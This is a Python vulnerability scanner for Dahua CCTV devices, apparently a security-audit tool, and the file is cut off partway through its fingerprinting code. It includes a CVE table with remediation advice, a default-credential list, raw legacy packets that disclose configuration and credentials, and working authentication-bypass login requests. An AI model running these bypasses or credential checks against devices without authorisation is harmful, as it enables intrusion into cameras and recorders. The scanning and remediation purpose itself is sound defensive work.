#!/usr/bin/env python3
"""
Dahua Vulnerability Scanner (Enhanced Edition for DahuaConsole)

Standalone security scanner for Dahua (and OEM) CCTV devices.
Uses ONLY the Python standard library - no pwntools required.

Features:
  - Device fingerprinting (model, serial, firmware, realm) without authentication
  - CIDR / IP-range network scanning with threaded port probing
  - Automated vulnerability checks against publicly documented CVEs:
      * CVE-2017-3223 / CVE-2017-7921 / CVE-2017-7927 (Dahua backdoor Gen2/Gen3)
      * CVE-2017-7925 (weak Gen1 password hashes in the exposed passwd file)
      * CVE-2013-6117 (legacy DVR: unauthenticated DVRIP config/credential disclosure)
      * CVE-2021-33044 (NetKeyboard authentication bypass)
      * CVE-2021-33045 (Loopback authentication bypass)
      * CVE-2021-33046 (password reset access control, version-based check)
      * CVE-2023-3836 (Smart Park management platform unrestricted file upload -> RCE)
      * CVE-2024-13985 (Dahua EIMS capture_handle.action command injection -> RCE)
      * CVE-2025-31700 / CVE-2025-31701 / CVE-2025-31702 (version-based checks)
      * CVE-2026-29114 / CVE-2026-29115 / CVE-2026-29116 (version-based checks)
      * RTSP unauthenticated / default-credential stream access
      * ONVIF unauthenticated GetDeviceInformation / GetUsers / GetProfiles
      * Dahua default credentials (with lockout protection)
      * Debug services exposure (TCP/6789 bdconsole, telnet)
  - Dahua server platform checks (Smart Park upload, EIMS command injection)
    with optional benign RCE verification (--rce)
  - Colored console report + JSON export

Legal:
  This tool is intended for testing devices YOU OWN or are explicitly
  authorized to test. Unauthorized access to computer systems is illegal.

Credits:
  Original DahuaConsole: bashis <mcw noemail eu> (MIT)
  Protocol details from public PoCs by bashis (github.com/mcw0/PoC).
"""

import argparse
import base64
import hashlib
import http.client
import ipaddress
import json
import os
import re
import socket
import ssl
import struct
import sys
import threading
import time
from concurrent.futures import ThreadPoolExecutor, as_completed
from datetime import date, datetime, timezone

__version__ = '2.0.0-enhanced'

# ---------------------------------------------------------------- ANSI colors
if os.name == 'nt':
    os.system('')  # enable ANSI on modern Windows terminals

RESET = '\033[0m'
RED = '\033[91m'
GREEN = '\033[92m'
YELLOW = '\033[93m'
BLUE = '\033[94m'
MAGENTA = '\033[95m'
CYAN = '\033[96m'
WHITE = '\033[97m'
BOLD = '\033[1m'

SEVERITY_COLOR = {
    'Critical': RED,
    'High': MAGENTA,
    'Medium': YELLOW,
    'Low': CYAN,
    'Info': GREEN,
}


def p32be(value):
    return struct.pack('>I', value & 0xFFFFFFFF)


def p64be(value):
    return struct.pack('>Q', value & 0xFFFFFFFFFFFFFFFF)


def u32be(data):
    return struct.unpack('>I', data)[0]


def u16be(data):
    return struct.unpack('>H', data)[0]


def log_info(msg):
    print('[{}] {}'.format(datetime.now().strftime('%H:%M:%S'), msg))


def log_ok(msg):
    print('{}[+]{} {}'.format(GREEN, RESET, msg))


def log_warn(msg):
    print('{}[!]{} {}'.format(YELLOW, RESET, msg))


def log_fail(msg):
    print('{}[-]{} {}'.format(RED, RESET, msg))


def log_head(msg):
    print('\n{}{}== {} =={}'.format(BOLD, CYAN, msg, RESET))


# ---------------------------------------------------------------- Dahua hashes
def dahua_gen1_hash(password):
    """Dahua Gen1 hash: MD5 -> 8 char compressed (DahuaHashCreator algorithm)."""
    digest = hashlib.md5(password.encode('latin-1')).digest()
    out = []
    for i in range(0, 16, 2):
        b = (digest[i] + digest[i + 1]) % 62
        if b < 10:
            b += 48
        elif b < 36:
            b += 55
        else:
            b += 61
        out.append(chr(b))
    return ''.join(out)


def dahua_gen2_md5_hash(username, password, realm, random_):
    """Dahua Gen2 (DHIP/Web) random MD5 hash."""
    pwd_hash = hashlib.md5(
        '{}:{}:{}'.format(username, realm, password).encode('latin-1')
    ).hexdigest().upper()
    return hashlib.md5(
        '{}:{}:{}'.format(username, random_, pwd_hash).encode('latin-1')
    ).hexdigest().upper()


def dahua_dvrip_md5_hash(username, random_, gen1):
    """Dahua (gen1) DVRIP random MD5 password hash."""
    return hashlib.md5(
        '{}:{}:{}'.format(username, random_, gen1).encode('latin-1')
    ).hexdigest().upper()


def dvrip_login_hash(username, password, realm, random_):
    """Full DVRIP login hash: user&&<gen2><dvrip-md5>."""
    gen2 = dahua_gen2_md5_hash(username, password, realm, random_)
    gen1 = dahua_gen1_hash(password)
    dvrip = dahua_dvrip_md5_hash(username, random_, gen1)
    return '{}&&{}{}'.format(username, gen2, dvrip)


# ---------------------------------------------------------------- Packet magic
DHIP_MAGIC = b'\x20\x00\x00\x00DHIP'
DVRIP_MAGIC = b'\xff\x00'

DVRIP_REALM_REQUEST = p32be(0xa0010000) + b'\x00' * 20 + p64be(0x050201010000a1aa)
DVRIP_LOGIN_HDR = p32be(0xa0050000)  # + p32(len(hash)) + 16 zeros + p64(0x050200080000a1aa)

# CVE-2013-6117 (legacy DVRs): 32-byte unauthenticated "config" command packets.
# Byte layout taken from the public PoCs (depthsecurity/milo2012). A vulnerable
# DVR answers the 0xa1 probe with 0xb1 00 00 58 ... without any login.
DVRIP_2013_DETECT = b'\xa1\x00\x00\x00' + b'\x00' * 28
DVRIP_2013_DETECT_OK = b'\xb1\x00\x00\x58\x00\x00\x00\x00'
DVRIP_2013_VERSION = (b'\xa4\x00\x00\x00\x00\x00\x00\x00\x08\x00\x00\x00' + b'\x00' * 20)
DVRIP_2013_SERIAL = (b'\xa4\x00\x00\x00\x00\x00\x00\x00\x07\x00\x00\x00' + b'\x00' * 20)
DVRIP_2013_USERS = (b'\xa6\x00\x00\x00\x00\x00\x00\x00\x09\x00\x00\x00' + b'\x00' * 20)
DVRIP_2013_DDNS = (b'\xa3\x00\x00\x00\x00\x00\x00\x00config\x00\x00\x8c\x00\x00\x00' +
                   b'\x00' * 12)

DEFAULT_PORTS = [23, 80, 443, 554, 34567, 37777, 5000, 6789, 8899]

# logical service -> default physical port (can be overridden via port_map)
SERVICE_PORTS = {
    'http': 80,
    'https': 443,
    'rtsp': 554,
    'dhip': 5000,
    'dvrip': 37777,
    'dvrip_alt': 34567,
    'onvif': 8899,
    'bdconsole': 6789,
    'telnet': 23,
}

# logical service -> default physical port (can be overridden via port_map)
SERVICE_PORTS = {
    'http': 80,
    'https': 443,
    'rtsp': 554,
    'dhip': 5000,
    'dvrip': 37777,
    'dvrip_alt': 34567,
    'onvif': 8899,
    'bdconsole': 6789,
    'telnet': 23,
}

PORT_NAMES = {
    23: 'telnet',
    80: 'http',
    443: 'https',
    554: 'rtsp',
    34567: 'dvrip-alt',
    37777: 'dvrip',
    5000: 'dhip',
    6789: 'bdconsole (debug)',
    8899: 'onvif',
}


# ---------------------------------------------------------------- CVE database
CVE_DB = [
    {
        'cve': 'CVE-2017-3223 / CVE-2017-7921 / CVE-2017-7927',
        'title': 'Dahua backdoor (Gen2/Gen3): unauthenticated user database download + pass-the-hash',
        'severity': 'Critical',
        'cvss': 9.8,
        'affected': 'Dahua firmware before April 2017 (Gen2: /current_config/passwd, Gen3: /current_config/Account1)',
        'remediation': 'Update firmware to the latest version from the Dahua download center. '
                       'No configuration change can mitigate this; the web server itself serves the files.',
        'ref': 'https://github.com/mcw0/PoC/blob/master/dahua-backdoor.txt',
    },
    {
        'cve': 'CVE-2021-33044',
        'title': 'Authentication bypass via NetKeyboard logon type (clientType="NetKeyboard")',
        'severity': 'Critical',
        'cvss': 9.8,
        'affected': 'Dahua IPC/VTH/VTO and OEM firmware older than June 2021',
        'remediation': 'Update firmware to the fixed release (June 2021 or later) from the Dahua security advisory 957.',
        'ref': 'https://www.dahuasecurity.com/support/cybersecurity/details/957',
    },
    {
        'cve': 'CVE-2021-33045',
        'title': 'Authentication bypass via Loopback logon type (ipAddr=127.0.0.1, loginType=Loopback)',
        'severity': 'Critical',
        'cvss': 9.8,
        'affected': 'Dahua IPC/VTH/VTO/NVR/DVR firmware older than beginning/mid 2020',
        'remediation': 'Update firmware to the fixed release (2020 or later) from the Dahua security advisory 957.',
        'ref': 'https://www.dahuasecurity.com/support/cybersecurity/details/957',
    },
    {
        'cve': 'CVE-2021-33046',
        'title': 'Access control vulnerability in the password reset process (specific deployments)',
        'severity': 'High',
        'cvss': 8.1,
        'affected': 'Products with firmware built between 2017-01 and 2021-07 (version-based detection)',
        'remediation': 'Update firmware to the fixed release listed in the Dahua advisory; '
                       'make sure security questions / reset codes are properly configured.',
        'ref': 'https://www.dahuasecurity.com/about-dahua/news-events/notice/'
               'security-advisory---access-control-vulnerability-found-in-some-dahua-products',
    },
    {
        'cve': 'CVE-2013-6117',
        'title': 'Legacy Dahua DVR: unauthenticated configuration and credential disclosure (DVRIP)',
        'severity': 'Critical',
        'cvss': 9.8,
        'affected': 'Dahua DVR firmware 2.608.x era (2013, incl. OEM/rebranded units)',
        'remediation': 'These DVRs are end-of-life; install the last available firmware, change every '
                       'password (device + DDNS/SMTP/FTP configured on it) and isolate the device.',
        'ref': 'https://www.exploit-db.com/exploits/29673',
    },
    {
        'cve': 'CVE-2017-7925',
        'title': 'Weak unsalted Gen1 password hashes exposed in the downloaded passwd configuration file',
        'severity': 'Critical',
        'cvss': 9.8,
        'affected': 'Same Gen2 firmware as CVE-2017-7927 (before April 2017)',
        'remediation': 'Update firmware and change all passwords; the leaked 8-char hashes allow '
                       'offline dictionary recovery and pass-the-hash.',
        'ref': 'https://www.cisa.gov/news-events/ics-advisories/icsa-17-124-02',
    },
    {
        'cve': 'CVE-2023-3836',
        'title': 'Dahua Smart Park management platform: unrestricted file upload leading to RCE',
        'severity': 'Critical',
        'cvss': 9.8,
        'affected': 'Smart Park (zhihui-yuanqu) integrated management platform up to 20230713 '
                    '(server product, not a camera)',
        'remediation': 'Upgrade the platform to the fixed release; restrict/waf the upload endpoints '
                       '(/emap/devicePoint_addImgIco and /publishing/publishing/material/file/video).',
        'ref': 'https://nvd.nist.gov/vuln/detail/CVE-2023-3836',
    },
    {
        'cve': 'CVE-2024-13985',
        'title': 'Dahua EIMS: unauthenticated OS command injection in capture_handle.action (RCE)',
        'severity': 'Critical',
        'cvss': 10.0,
        'affected': 'Dahua EIMS (Enterprise Information Management System) before 2240008 '
                    '(server product, not a camera)',
        'remediation': 'Upgrade EIMS to 2240008 or later and never expose it to untrusted networks.',
        'ref': 'https://nvd.nist.gov/vuln/detail/CVE-2024-13985',
    },
    {
        'cve': 'CVE-2025-31700',
        'title': 'Buffer overflow via specially crafted packets (service disruption, potential RCE)',
        'severity': 'High',
        'cvss': 8.1,
        'affected': 'Certain IPC-1XXX/IPC-2XXX/IPC-WX/IPC-ECXX and SD3A/SD2A/SD3D/SDT2A/SD2C models, '
                    'firmware built before 2025-04-16 (version-based detection)',
        'remediation': 'Update firmware; keep ASLR enabled (devices with ASLR are harder to exploit '
                       'for code execution but remain crashable).',
        'ref': 'https://nvd.nist.gov/vuln/detail/CVE-2025-31700',
    },
    {
        'cve': 'CVE-2025-31701',
        'title': 'Buffer overflow via specially crafted packets (service disruption, potential RCE)',
        'severity': 'High',
        'cvss': 8.1,
        'affected': 'Certain IPC-1XXX/IPC-2XXX/IPC-WX/IPC-ECXX and SD3A/SD2A/SD3D/SDT2A/SD2C models, '
                    'firmware built before 2025-04-16 (version-based detection)',
        'remediation': 'Update firmware; keep ASLR enabled (devices with ASLR are harder to exploit '
                       'for code execution but remain crashable).',
        'ref': 'https://nvd.nist.gov/vuln/detail/CVE-2025-31701',
    },
    {
        'cve': 'CVE-2025-31702',
        'title': 'Admin password tampering via P2P/cloud update path -> privilege escalation (DHCC-SA-202510-001)',
        'severity': 'Medium',
        'cvss': 6.8,
        'affected': 'Certain IPC-1XXX/IPC-2XXX/IPC-WX/IPC-ECXX, SD3A/SD2A/SD3D/SDT2A/SD2C and '
                    'TPC-AEBF5201/TPC-CA models, firmware built before 2025-07-01 (version-based detection)',
        'remediation': 'Update firmware (builds of 2025-07-01 or later are fixed) and disable '
                       'unused P2P / Easy4IP cloud access.',
        'ref': 'https://nvd.nist.gov/vuln/detail/CVE-2025-31702',
    },
    {
        'cve': 'CVE-2026-29114',
        'title': 'Device CA root certificate can be obtained by a remote attacker',
        'severity': 'Low',
        'cvss': 2.3,
        'affected': 'Certain IPC models, firmware built before 2026-04-15 (version-based detection)',
        'remediation': 'Update firmware, rotate TLS configuration, and remove any device CA roots '
                       'that were installed on client machines (trust-store hygiene).',
        'ref': 'https://www.cve.org/CVERecord?id=CVE-2026-29114',
    },
    {
        'cve': 'CVE-2026-29115',
        'title': 'Authenticated remote denial of service via specially crafted packet (device reboot)',
        'severity': 'Medium',
        'cvss': 6.9,
        'affected': 'Certain IPC and SD models, firmware built before 2026-03-26 (version-based '
                    'detection only - active DoS verification is intentionally NOT implemented)',
        'remediation': 'Update firmware (builds of 2026-03-26 or later are fixed) from the '
                       'Dahua download center.',
        'ref': 'https://www.cve.org/CVERecord?id=CVE-2026-29115',
    },
    {
        'cve': 'CVE-2026-29116',
        'title': 'Unauthenticated remote denial of service via specially crafted packet (device reboot)',
        'severity': 'High',
        'cvss': 8.7,
        'affected': 'Certain IPC/SD/NVR/XVR/EVS/VTO/VTH/ASI/TPC models, firmware built before '
                    '2026-03-26 (version-based detection only - active DoS verification is '
                    'intentionally NOT implemented)',
        'remediation': 'Update firmware (builds of 2026-03-26 or later are fixed) from the '
                       'Dahua download center.',
        'ref': 'https://www.cve.org/CVERecord?id=CVE-2026-29116',
    },
    {
        'cve': 'RTSP-UNAUTH',
        'title': 'RTSP stream accessible without authentication (unauthenticated DESCRIBE)',
        'severity': 'Critical',
        'cvss': 9.1,
        'affected': 'Device configuration issue / old firmware',
        'remediation': 'Enable RTSP authentication, change default credentials, or firewall port 554.',
        'ref': 'https://portforward.com/rtsp/',
    },
    {
        'cve': 'RTSP-DEFAULT-CRED',
        'title': 'RTSP accessible with default credentials',
        'severity': 'High',
        'cvss': 8.1,
        'affected': 'Device configuration issue',
        'remediation': 'Change the administrator password from its default value.',
        'ref': '',
    },
    {
        'cve': 'ONVIF-UNAUTH',
        'title': 'ONVIF services accessible without authentication (GetDeviceInformation / GetUsers / GetProfiles)',
        'severity': 'High',
        'cvss': 7.5,
        'affected': 'Old firmware / ONVIF user not configured',
        'remediation': 'Configure ONVIF users in the web UI (Settings -> System -> Security -> ONVIF) '
                       'and update firmware.',
        'ref': '',
    },
    {
        'cve': 'DEFAULT-CRED',
        'title': 'Dahua default administrative credentials are in use',
        'severity': 'Critical',
        'cvss': 9.8,
        'affected': 'Device configuration issue',
        'remediation': 'Change the administrator password immediately, disable unused accounts '
                       '(888888 / 666666 on old firmware).',
        'ref': '',
    },
    {
        'cve': 'BD-CONSOLE',
        'title': 'Dahua debug console (bdconsole) exposed on TCP/6789',
        'severity': 'Medium',
        'cvss': 5.3,
        'affected': 'All firmware (debug service should never be reachable)',
        'remediation': 'Firewall TCP/6789 from untrusted networks and update firmware '
                       '(ask Dahua to remove debug code).',
        'ref': 'https://github.com/mcw0/PoC/blob/master/dahua-backdoor.txt',
    },
    {
        'cve': 'TELNET-OPEN',
        'title': 'Telnet service exposed on TCP/23',
        'severity': 'Medium',
        'cvss': 5.3,
        'affected': 'Device configuration issue',
        'remediation': 'Disable telnet (it is only needed for vendor debugging) and firewall TCP/23.',
        'ref': '',
    },
]

DEFAULT_CREDS = [
    ('admin', 'admin'),
    ('admin', 'admin1234'),
    ('admin', 'dahua'),
    ('888888', '888888'),
    ('666666', '666666'),
]


# ---------------------------------------------------------------- Protocol layer
class DahuaProto:
    """Raw DVRIP / DHIP / HTTP / RTSP / ONVIF client using stdlib sockets only."""

    def __init__(self, host, timeout=5.0, debug=False):
        self.host = host
        self.timeout = timeout
        self.debug = debug

    # -- helpers ---------------------------------------------------------
    def _tcp_connect(self, port, timeout=None):
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(timeout or self.timeout)
        sock.connect((self.host, port))
        return sock

    @staticmethod
    def _recv_all(sock, first=32, timeout=3.0):
        """Receive a full Dahua response: 32-byte header + body(length aware)."""
        sock.settimeout(timeout)
        buf = b''
        deadline = time.time() + timeout
        # get at least the header
        while len(buf) < 32 and time.time() < deadline:
            try:
                chunk = sock.recv(4096)
            except socket.timeout:
                break
            if not chunk:
                break
            buf += chunk
        if len(buf) < 32:
            return buf
        # determine expected length
        total = None
        if buf[4:8] == b'DHIP':
            total = 32 + u32be(buf[16:20])
        elif buf[0:2] == DVRIP_MAGIC:
            total = 32 + u32be(buf[4:8])
        if total is not None:
            while len(buf) < total and time.time() < deadline:
                try:
                    chunk = sock.recv(4096)
                except socket.timeout:
                    break
                if not chunk:
                    break
                buf += chunk
        return buf

    # -- DVRIP ------------------------------------------------------------
    def dvrip_realm(self, port=37777):
        """Request realm (also works as unauthenticated fingerprint)."""
        try:
            sock = self._tcp_connect(port)
            try:
                sock.sendall(DVRIP_REALM_REQUEST)
                data = self._recv_all(sock, timeout=self.timeout)
            finally:
                sock.close()
        except (socket.timeout, ConnectionRefusedError, OSError):
            return None
        if not data or data[0:2] != DVRIP_MAGIC:
            return None
        text = data.decode('latin-1', errors='replace')
        if 'Login to' not in text:
            return None
        try:
            line = text[text.find('Login to'):text.find('\r\n')]
            # "Login to <realm>:<random>"
            realm, random_ = line[len('Login to '):].rsplit(':', 1)
            return {'realm': realm, 'random': random_, 'raw': line}
        except ValueError:
            return None

    def dvrip_login(self, username, password, port=37777):
        """Full DVRIP login. Returns dict with keys: success/locked/tries_left/error."""
        realm_data = self.dvrip_realm(port)
        if not realm_data:
            return {'success': False, 'error': 'no realm'}
        login_hash = dvrip_login_hash(username, password, realm_data['realm'], realm_data['random'])
        header = (DVRIP_LOGIN_HDR + p32be(len(login_hash)) + b'\x00' * 16 +
                  p64be(0x050200080000a1aa))
        try:
            sock = self._tcp_connect(port)
            try:
                sock.sendall(header + login_hash.encode('latin-1'))
                data = self._recv_all(sock, timeout=self.timeout)
            finally:
                sock.close()
        except (socket.timeout, ConnectionRefusedError, OSError) as exc:
            return {'success': False, 'error': str(exc)}
        if not data or len(data) < 12:
            return {'success': False, 'error': 'short response'}
        error_code = data[8:12]
        result = {'success': False, 'error_code': error_code.hex()}
        if error_code[:2] == b'\x00\x08':
            result['success'] = True
        elif error_code[:2] == b'\x01\x00':
            # authentication failed; AuthCode[0:2] holds remaining tries on many firmwares
            tries = None
            if len(data) >= 30:
                try:
                    tries = u16be(data[28:30])
                except struct.error:
                    pass
            result['tries_left'] = tries
        elif error_code[:2] == b'\x01\x04':
            result['locked'] = True
        return result

    def dvrip_2013_query(self, packet, port=37777):
        """CVE-2013-6117: send one legacy 32-byte config command, return raw reply bytes."""
        try:
            sock = self._tcp_connect(port)
            try:
                sock.sendall(packet)
                buf = b''
                while len(buf) < 4096:
                    if buf:
                        sock.settimeout(0.3)  # legacy replies come in one burst
                    try:
                        chunk = sock.recv(4096)
                    except socket.timeout:
                        break
                    if not chunk:
                        break
                    buf += chunk
                return buf or None
            finally:
                sock.close()
        except (socket.timeout, ConnectionRefusedError, OSError):
            return None

    # -- DHIP ---------------------------------------------------------
    def dhip_packet(self, session_id, call_id, payload):
        body = payload if isinstance(payload, bytes) else payload.encode('latin-1')
        header = (DHIP_MAGIC + p32be(session_id) + p32be(call_id) + p32be(len(body)) +
                  p32be(0) + p32be(len(body)) + p32be(0))
        return header + body

    def dhip_call(self, sock, query, call_id=1):
        payload = json.dumps(query)
        sock.sendall(self.dhip_packet(query.get('session', 0), call_id, payload))
        data = self._recv_all(sock, timeout=self.timeout)
        if not data or len(data) < 32 or data[4:8] != b'DHIP':
            return None
        body = data[32:]
        if not body:
            return None
        try:
            return json.loads(body.decode('latin-1', errors='replace'))
        except ValueError:
            return None

    def dhip_global_login_first(self, sock, username='admin'):
        """First login step; returns (session, random, realm) or None."""
        query = {
            'id': 10000,
            'method': 'global.login',
            'params': {
                'clientType': 'Web3.0',
                'ipAddr': '(null)',
                'loginType': 'Direct',
                'password': '',
                'userName': username,
            },
            'session': 0,
        }
        reply = self.dhip_call(sock, query, call_id=10000)
        if not reply:
            return None
        params = reply.get('params') or {}
        if params.get('random') and params.get('realm'):
            return {
                'session': reply.get('session', 0),
                'random': params.get('random'),
                'realm': params.get('realm'),
                'encryption': params.get('encryption'),
            }
        # some firmwares answer result:true straight away (anonymous login enabled)
        if reply.get('result'):
            return {
                'session': reply.get('session', 0),
                'random': params.get('random', ''),
                'realm': params.get('realm', ''),
                'encryption': params.get('encryption', ''),
                'direct_success': True,
            }
        return None

    def dhip_netkeyboard_bypass(self, port=5000, username='admin'):
        """CVE-2021-33044: clientType=NetKeyboard bypasses authentication."""
        query = {
            'id': 1,
            'method': 'global.login',
            'params': {
                'userName': username,
                'loginType': 'Direct',
                'clientType': 'NetKeyboard',
                'authorityType': 'Default',
                'passwordType': 'Default',
                'password': 'Not Used',
            },
            'session': 0,
        }
        try:
            sock = self._tcp_connect(port)
            try:
                reply = self.dhip_call(sock, query, call_id=1)
            finally:
                sock.close()
        except (socket.timeout, ConnectionRefusedError, OSError):
            return None
        if not reply:
            return None
        return {'vulnerable': bool(reply.get('result')), 'reply': reply}

    def dhip_loopback_bypass(self, port=5000, username='admin', password='admin'):
        """CVE-2021-33045: ipAddr=127.0.0.1 + loginType=Loopback bypasses authentication."""
        query = {
            'id': 1,
            'method': 'global.login',
            'params': {
                'userName': username,
                'ipAddr': '127.0.0.1',
                'loginType': 'Loopback',
                'clientType': 'Local',
                'authorityType': 'Default',
                'passwordType': 'Plain',
                'password': password,
            },
            'session': 0,
        }
        try:
            sock = self._tcp_connect(port)
            try:
                reply = self.dhip_call(sock, query, call_id=1)
            finally:
                sock.close()
        except (socket.timeout, ConnectionRefusedError, OSError):
            return None
        if not reply:
            return None
        return {'vulnerable': bool(reply.get('result')), 'reply': reply}

    def dhip_login(self, username, password, port=5000):
        """Regular authenticated DHIP login (returns RPC handle info or None)."""
        try:
            sock = self._tcp_connect(port)
        except (socket.timeout, ConnectionRefusedError, OSError):
            return None
        try:
            first = self.dhip_global_login_first(sock, username)
            if not first:
                return None
            if first.get('direct_success'):
                return {'session': first['session'], 'sock': None, 'username': username}
            hash_ = dahua_gen2_md5_hash(username, password, first['realm'], first['random'])
            query = {
                'id': 10001,
                'method': 'global.login',
                'session': first['session'],
                'params': {
                    'userName': username,
                    'password': hash_,
                    'clientType': 'Web3.0',
                    'ipAddr': '(null)',
                    'loginType': 'Direct',
                    'authorityType': 'Default',
                },
            }
            reply = self.dhip_call(sock, query, call_id=10001)
            if not reply or not reply.get('result'):
                return None
            return {'session': first['session'], 'sock': sock, 'username': username}
        finally:
            try:
                sock.close()
            except OSError:
                pass

    # -- HTTP ------------------------------------------------------------
    def _http_request(self, method, path, body=None, headers=None, port=80, https=False):
        """Raw HTTP request, returns (status, headers, body) or None."""
        try:
            if https:
                ctx = ssl._create_unverified_context()
                conn = http.client.HTTPSConnection(self.host, port, timeout=self.timeout, context=ctx)
            else:
                conn = http.client.HTTPConnection(self.host, port, timeout=self.timeout)
            conn.request(method, path, body=body, headers=headers or {'User-Agent': 'Dahua/3.0'})
            resp = conn.getresponse()
            data = resp.read()
            resp_headers = dict(resp.getheaders())
            status = resp.status
            conn.close()
            return status, resp_headers, data
        except (socket.timeout, ConnectionRefusedError, OSError):
            return None

    def http_get(self, path, port=80, https=False):
        """Raw HTTP GET, returns (status, headers, body) or None."""
        return self._http_request('GET', path, None, {'User-Agent': 'Dahua/3.0'}, port, https)

    def http_post_multipart(self, path, files, fields=None, port=80, https=False):
        """POST multipart/form-data.

        files:   list of (field_name, filename, content) tuples
        fields:  list of (name, value) plain form fields
        Returns (status, headers, body) or None.
        """
        boundary = '----DahuaConsole{}'.format(os.urandom(8).hex())
        body = b''
        for name, value in (fields or []):
            body += ('--{0}\r\nContent-Disposition: form-data; name="{1}"\r\n\r\n{2}\r\n'
                     .format(boundary, name, value)).encode('latin-1')
        for field, filename, content in files:
            body += ('--{0}\r\nContent-Disposition: form-data; name="{1}"; filename="{2}"\r\n'
                     'Content-Type: application/octet-stream\r\n\r\n'
                     .format(boundary, field, filename)).encode('latin-1')
            body += content if isinstance(content, bytes) else str(content).encode('latin-1')
            body += b'\r\n'
        body += ('--{}--\r\n'.format(boundary)).encode('latin-1')
        return self._http_request(
            'POST', path, body,
            {'Content-Type': 'multipart/form-data; boundary={}'.format(boundary),
             'User-Agent': 'Mozilla/5.0'},
            port, https)

    def http_rpc2_login(self, params, port=80, https=False):
        """POST /RPC2_Login with the given params (JSON API used by the web UI)."""
        query = {'method': 'global.login', 'params': params, 'id': 10000}
        try:
            if https:
                ctx = ssl._create_unverified_context()
                conn = http.client.HTTPSConnection(self.host, port, timeout=self.timeout, context=ctx)
            else:
                conn = http.client.HTTPConnection(self.host, port, timeout=self.timeout)
            conn.request(
                'POST', '/RPC2_Login',
                body=json.dumps(query),
                headers={'Content-Type': 'application/json', 'X-Requested-With': 'XMLHttpRequest'})
            resp = conn.getresponse()
            body = resp.read()
            conn.close()
            try:
                return json.loads(body.decode('latin-1', errors='replace'))
            except ValueError:
                return None
        except (socket.timeout, ConnectionRefusedError, OSError):
            return None

    # -- RTSP ---------------------------------------------------------
    def rtsp_request(self, method, path='/', port=554, auth=None):
        """Send one RTSP request, returns (status_line, headers, body)."""
        req = '{} rtsp://{}:{}{} RTSP/1.0\r\nCSeq: {}\r\n'.format(method, self.host, port, path, 1)
        if auth:
            token = base64.b64encode(auth.encode('latin-1')).decode('latin-1')
            req += 'Authorization: Basic {}\r\n'.format(token)
        req += '\r\n'
        try:
            sock = self._tcp_connect(port)
            try:
                sock.sendall(req.encode('latin-1'))
                sock.settimeout(self.timeout)
                buf = b''
                deadline = time.time() + self.timeout
                while time.time() < deadline:
                    try:
                        chunk = sock.recv(4096)
                    except socket.timeout:
                        break
                    if not chunk:
                        break
                    buf += chunk
                    if b'\r\n\r\n' in buf and method != 'DESCRIBE':
                        break
                    if method == 'DESCRIBE' and buf.endswith(b'\r\n\r\n'):
                        break
            finally:
                sock.close()
        except (socket.timeout, ConnectionRefusedError, OSError):
            return None
        if not buf:
            return None
        text = buf.decode('latin-1', errors='replace')
        status_line = text.split('\r\n')[0] if text else ''
        headers = {}
        for line in text.split('\r\n')[1:]:
            if ':' in line:
                key, _, value = line.partition(':')
                headers[key.strip().lower()] = value.strip()
        return status_line, headers, text

    # -- ONVIF -------------------------------------------------------
    ONVIF_GET_DEVICE_INFO = (
        '<s:Envelope xmlns:s="http://www.w3.org/2003/05/soap-envelope">'
        '<s:Body><GetDeviceInformation xmlns="http://www.onvif.org/ver10/device/wsdl"/>'
        '</s:Body></s:Envelope>')

    ONVIF_GET_USERS = (
        '<s:Envelope xmlns:s="http://www.w3.org/2003/05/soap-envelope">'
        '<s:Body><GetUsers xmlns="http://www.onvif.org/ver10/device/wsdl"/>'
        '</s:Body></s:Envelope>')

    ONVIF_GET_PROFILES = (
        '<s:Envelope xmlns:s="http://www.w3.org/2003/05/soap-envelope">'
        '<s:Body><GetProfiles xmlns="http://www.onvif.org/ver10/media/wsdl"/>'
        '</s:Body></s:Envelope>')

    def onvif_call(self, soap_body, service='device', port=80, https=False):
        path = {
            'device': '/onvif/device_service',
            'media': '/onvif/media_service',
        }.get(service, '/onvif/device_service')
        try:
            if https:
                ctx = ssl._create_unverified_context()
                conn = http.client.HTTPSConnection(self.host, port, timeout=self.timeout, context=ctx)
            else:
                conn = http.client.HTTPConnection(self.host, port, timeout=self.timeout)
            conn.request(
                'POST', path, body=soap_body,
                headers={'Content-Type': 'application/soap+xml; charset=utf-8'})
            resp = conn.getresponse()
            body = resp.read().decode('latin-1', errors='replace')
            status = resp.status
            conn.close()
            return status, body
        except (socket.timeout, ConnectionRefusedError, OSError):
            return None


# ---------------------------------------------------------------- Fingerprint
class DahuaFingerprint:
    """Collect a device fingerprint without authentication (where possible)."""

    DAHUA_REALM_RE = re.compile(r'Login to\s+([^\r\n"]+)', re.IGNORECASE)

    def __init__(self, host, timeout=5.0, ports=None, port_map=None):
        self.host = host
        self.timeout = timeout
        self.proto = DahuaProto(host, timeout)
        self.ports = ports or DEFAULT_PORTS
        self.pmap = dict(SERVICE_PORTS)
        if port_map:
            self.pmap.update(port_map)

    def port_scan(self, ports=None, threads=32):
        """TCP connect scan. Returns {port: bool}."""
        if ports is None:
            ports = sorted(set(list(self.ports) + list(self.pmap.values())))

        def probe(port):
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(self.timeout)
                sock.connect((self.host, port))
                sock.close()
                return port, True
            except OSError:
                return port, False

        results = {}
        with ThreadPoolExecutor(max_workers=min(threads, max(1, len(ports)))) as pool:
            futures = [pool.submit(probe, p) for p in ports]
            for future in as_completed(futures):
                port, state = future.result()
                results[port] = state
        return dict(sorted(results.items()))

    def http_realm(self, port=80, https=False):
        """Extract the Digest realm from a 401 response (e.g. 'Login to dahua.2000')."""
        resp = self.proto.http_get('/', port=port, https=https)
        if not resp:
            return None
        status, headers, _ = resp
        auth = headers.get('www-authenticate', '') or headers.get('WWW-Authenticate', '')
        match = self.DAHUA_REALM_RE.search(auth)
        if match:
            return match.group(1).strip().strip('"')
        return None

    def collect(self, open_ports=None):
        """Build the fingerprint dict from all unauthenticated sources."""
        fp = {
            'host': self.host,
            'device_type': None,
            'realm': None,
            'serial': None,
            'model': None,
            'firmware': None,
            'open_ports': {},
            'is_dahua': False,
            'sources': {},
        }
        if open_ports is None:
            open_ports = self.port_scan()
        for port, state in open_ports.items():
            if state:
                fp['open_ports'][port] = PORT_NAMES.get(port, 'unknown')

        # DVRIP realm (37777 preferred, 34567 fallback)
        for service in ('dvrip', 'dvrip_alt'):
            port = self.pmap[service]
            if open_ports.get(port):
                realm_data = self.proto.dvrip_realm(port)
                if realm_data:
                    fp['realm'] = realm_data['realm']
                    fp['is_dahua'] = True
                    fp['sources']['dvrip'] = 'Login to {}:{}'.format(
